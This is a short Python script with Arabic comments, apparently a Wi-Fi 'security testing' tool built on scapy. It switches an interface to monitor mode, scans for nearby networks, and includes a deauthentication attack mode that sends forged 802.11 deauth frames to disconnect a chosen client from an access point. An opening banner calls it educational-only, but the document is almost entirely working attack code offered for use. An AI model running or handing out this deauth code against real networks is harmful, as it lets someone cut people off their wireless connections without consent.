#!/usr/bin/env python3
import argparse
import subprocess
from scapy.all import *

# تحذير أمني
print("""
\033[91m
⚠️  هذه الأداة للأغراض التعليمية فقط ⚠️
استخدامها على شبكات دون إذن صريح غير قانوني
أنت المسؤول الوحيد عن أفعالك
\033[0m
""")

def enable_monitor_mode(interface):
    subprocess.run(["sudo", "ifconfig", interface, "down"])
    subprocess.run(["sudo", "iwconfig", interface, "mode", "monitor"])
    subprocess.run(["sudo", "ifconfig", interface, "up"])
    print(f"[+] تم تفعيل وضع المراقبة على {interface}")

def scan_networks(interface, duration=10):
    print(f"[+] بدء مسح الشبكات...")
    networks = []
    
    def packet_handler(pkt):
        if pkt.haslayer(Dot11Beacon):
            ssid = pkt[Dot11Elt].info.decode() if pkt[Dot11Elt].info else "<مخفي>"
            bssid = pkt[Dot11].addr2
            channel = int(ord(pkt[Dot11Elt:3].info))
            networks.append((ssid, bssid, channel))
    
    sniff(iface=interface, prn=packet_handler, timeout=duration)
    
    print("\nالشبكات المكتشفة:")
    for i, (ssid, bssid, channel) in enumerate(networks):
        print(f"{i+1}. {ssid} ({bssid}) - القناة {channel}")

def deauth_attack(target, bssid, interface, count=3):
    print(f"[+] بدء هجوم إزالة المصادقة على {target}...")
    packet = RadioTap() / Dot11(
        addr1=target, addr2=bssid, addr3=bssid
    ) / Dot11Deauth()
    
    sendp(packet, iface=interface, count=count, inter=0.2, verbose=0)
    print("[✓] تم إرسال حزم Deauth")

def main():
    parser = argparse.ArgumentParser(description="أداة اختبار أمان Wi-Fi")
    parser.add_argument("-i", "--interface", required=True, help="واجهة الشبكة")
    parser.add_argument("-m", "--mode", choices=["scan", "deauth"], required=True)
    parser.add_argument("-t", "--target", help="عنوان MAC الهدف")
    parser.add_argument("-b", "--bssid", help="عنوان MAC لنقطة الوصول")
    args = parser.parse_args()

    enable_monitor_mode(args.interface)
    
    if args.mode == "scan":
        scan_networks(args.interface)
    elif args.mode == "deauth":
        if not args.target or not args.bssid:
            print("[-] يلزم تحديد --target و --bssid")
            return
        deauth_attack(args.target, args.bssid, args.interface)

if __name__ == "__main__":
    main()
